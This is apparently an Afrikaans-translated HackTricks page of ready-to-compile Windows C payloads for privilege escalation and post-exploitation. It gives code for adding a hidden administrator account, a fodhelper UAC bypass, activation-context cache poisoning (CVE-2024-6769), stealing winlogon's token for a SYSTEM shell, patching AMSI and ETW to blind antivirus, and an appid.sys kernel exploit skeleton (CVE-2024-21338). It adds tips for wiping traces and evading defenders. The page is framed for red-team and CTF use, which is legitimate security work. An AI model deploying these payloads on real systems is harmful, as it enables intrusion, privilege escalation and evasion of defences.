# <span class="translation-source-anchor" id="windows-c-payloads"></span>Windows C-loonvragte

{{#include ../../banners/hacktricks-training.md}}

Hierdie bladsy versamel **klein, selfstandige C-brokkies** wat handig te pas kom tydens plaaslike voorregte-eskalasie in Windows of na uitbuiting.  Elke loonvrag is ontwerp om **maklik te kopieer en plak**, vereis slegs die Windows API / C-looptyd en kan met `i686-w64-mingw32-gcc` (x86) of `x86_64-w64-mingw32-gcc` (x64) saamgestel word.

> ⚠️  Hierdie loonvragte neem aan dat die proses reeds die minimum voorregte het wat nodig is om die handeling uit te voer (bv. `SeDebugPrivilege`, `SeImpersonatePrivilege` of ’n medium-integriteitskonteks vir ’n UAC-omseiling).  Hulle is bedoel vir **rooi-span- of CTF-omgewings** waar die uitbuiting van ’n kwesbaarheid arbitrêre uitvoering van inheemse kode moontlik gemaak het.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>Voeg ’n plaaslike administrateurgebruiker by

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>UAC-omseiling – `fodhelper.exe`-registerkaping (medium → hoë integriteit)
Wanneer die vertroude binêre lêer **`fodhelper.exe`** uitgevoer word, raadpleeg dit die onderstaande registerpad **sonder om die `DelegateExecute`-werkwoord te filter**.  Deur ons opdrag onder daardie sleutel te plaas, kan ’n aanvaller UAC *omseil sonder* om ’n lêer na die skyf te skryf.<sup>[[1]](#references)</sup>

*Registerpad wat deur `fodhelper.exe` geraadpleeg word*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
’n Minimale PoC wat ’n verhoogde `cmd.exe` laat verskyn:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Getoets op Windows 10 22H2 en Windows 11 23H2 (opdaterings van Julie 2025). Die omseiling werk steeds omdat Microsoft nie die ontbrekende integriteitskontrole in die `DelegateExecute`-pad reggestel het nie.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>UAC-omseiling – vergiftiging van die aktiveringskontekskas (`ctfmon.exe`, CVE-2024-6769)
Heraandrywing van skywe + vergiftiging van die aktiveringskontekskas werk steeds teen bygewerkte Windows 10/11-weergawes, omdat `ctfmon.exe` as ’n vertroude UI-proses met hoë integriteit loop en sonder probleme vanaf die oproeper se nagebootste `C:` skyf laai en enige DLL-aanwysings hergebruik wat `CSRSS` in die kas gestoor het. Die misbruik verloop soos volg: wys `C:` na berging wat deur die aanvaller beheer word, plaas ’n getrojaniseerde `msctf.dll`, begin `ctfmon.exe` om hoë integriteit te verkry, en vra dan vir `CSRSS` om ’n manifes in die kas te stoor wat ’n DLL herlei wat deur ’n outomaties verhoogde binêre lêer gebruik word (bv. `fodhelper.exe`), sodat die volgende begin jou loonvrag oorneem sonder ’n UAC-aanpor.<sup>[[5]](#references)</sup>

Praktiese werkvloei:
1. Berei ’n nagemaakte `%SystemRoot%\System32`-boom voor en kopieer die wettige binêre lêer wat jy wil kaap (dikwels `ctfmon.exe`).
2. Gebruik `DefineDosDevice(DDD_RAW_TARGET_PATH)` om `C:` binne jou proses te herlei, en behou `DDD_NO_BROADCAST_SYSTEM` sodat die verandering plaaslik bly.
3. Plaas jou DLL + manifes in die nagemaakte boom, roep `CreateActCtx/ActivateActCtx` om die manifes in die aktiveringskontekskas te plaas, en begin dan die outomaties verhoogde binêre lêer sodat dit die herleide DLL direk na jou dopkode oplos.
4. Vee die kasinskrywing uit (`sxstrace ClearCache`) of herlaai wanneer jy klaar is om aanvallerspore uit te wis.

<details>
<summary>C - Hulpfunksie vir nagemaakte skyf + manifesvergiftiging (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

Wenk vir opruiming: nadat jy SYSTEM verkry het, roep `sxstrace Trace -logfile %TEMP%\sxstrace.etl` en daarna `sxstrace Parse` wanneer jy toets—as jy jou manifesnaam in die logboek sien, kan verdedigers dit ook sien; verander dus die paaie met elke lopie.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>Spawn ’n SYSTEM-dop via tokenduplisering (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
As die huidige proses **beide** `SeDebug`- en `SeImpersonate`-regte het (tipies vir baie diensrekeninge), kan jy die token van `winlogon.exe` steel, dit dupliseer en ’n verhoogde proses begin:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
Sien hier vir ’n dieper verduideliking van hoe dit werk:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>AMSI- en ETW-pleistering in geheue (ontduiking van verdediging)
Die meeste moderne AV/EDR-enjins maak staat op **AMSI** en **ETW** om kwaadwillige gedrag te inspekteer.  As albei koppelvlakke vroeg binne die huidige proses gelap word, voorkom dit dat skripgebaseerde loonvragte (bv. PowerShell, JScript) geskandeer word.<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*Die pleister hierbo is prosesplaaslik; as jy ná die toepassing daarvan ’n nuwe PowerShell begin, sal dit sonder AMSI/ETW-inspeksie loop.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>Skep ’n kindproses as ’n Protected Process Light (PPL)
Versoek ’n PPL-beskermingsvlak vir ’n kindproses tydens skepping met `STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL`. Dit is ’n gedokumenteerde API en sal slegs slaag as die teikenbeeld onderteken is vir die aangevraagde ondertekenaarklas (Windows/WindowsLight/Antimalware/LSA/WinTcb).<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

Vlakke wat die meeste gebruik word:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Valideer die resultaat met Process Explorer/Process Hacker deur die Protection-kolom na te gaan.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Plaaslike diens -> Kern via `appid.sys` Slim-hash (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys` stel ’n toestelobjek (`\\.\\AppID`) bloot waarvan die smart-hash-instandhoudings-IOCTL funksiewysers wat deur die gebruiker verskaf word, aanvaar wanneer die oproeper as `LOCAL SERVICE` loop; Lazarus misbruik dit om PPL te deaktiveer en arbitrêre drywers te laai, dus behoort rooi spanne ’n gereedgemaakte sneller vir laboratoriumgebruik te hê.<sup>[[6]](#references)</sup>

Operasionele notas:
- Jy benodig steeds ’n `LOCAL SERVICE`-token. Steel dit van `Schedule` of `WdiServiceHost` met `SeImpersonatePrivilege`, en tree dan namens dié token op voordat jy aan die toestel raak, sodat die ACL-kontroles slaag.
- IOCTL `0x22A018` verwag ’n struktuur wat twee terugroepwysers bevat (navraag oor lengte + leesfunksie). Laat albei na gebruikersmodus-stompe wys wat ’n tokenoorwriting skep of ring-0-primitiewe karteer, maar hou die buffers RWX sodat KernelPatchGuard nie in die middel van die ketting ineenstort nie.
- Ná sukses, beëindig die nabootsing en laat die toestelhandvatsel los; verdedigers soek nou na onverwagte `Device\\AppID`-handvatsels, dus maak dit onmiddellik toe sodra jy die voorreg verkry het.

<details>
<summary>C - Skelet-sneller vir `appid.sys`-smart-hash-misbruik</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

Minimale regstelling vir ’n bewapende bouweergawe: karteer ’n RWX-afdeling met `VirtualAlloc`, kopieer jou tokendupliseringstub daarheen, stel `KernelThunk = section`, en wanneer `DeviceIoControl` terugkeer, behoort jy SYSTEM te wees, selfs onder PPL.

---

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Eerste inskrywing: Welkom en lêerlose UAC-omseiling (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [AMSI-omseiling deur geheuepleistering](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – minimale PPL-proseslanseerder](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [UpdateProcThreadAttribute-funksie (Win32-toepassings) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [Nuwe uitbuitingsketting maak Windows-UAC-omseiling moontlik](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus en die FudModule-rootkit: Verder as BYOVD met ’n admin-na-kernelnuldag](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
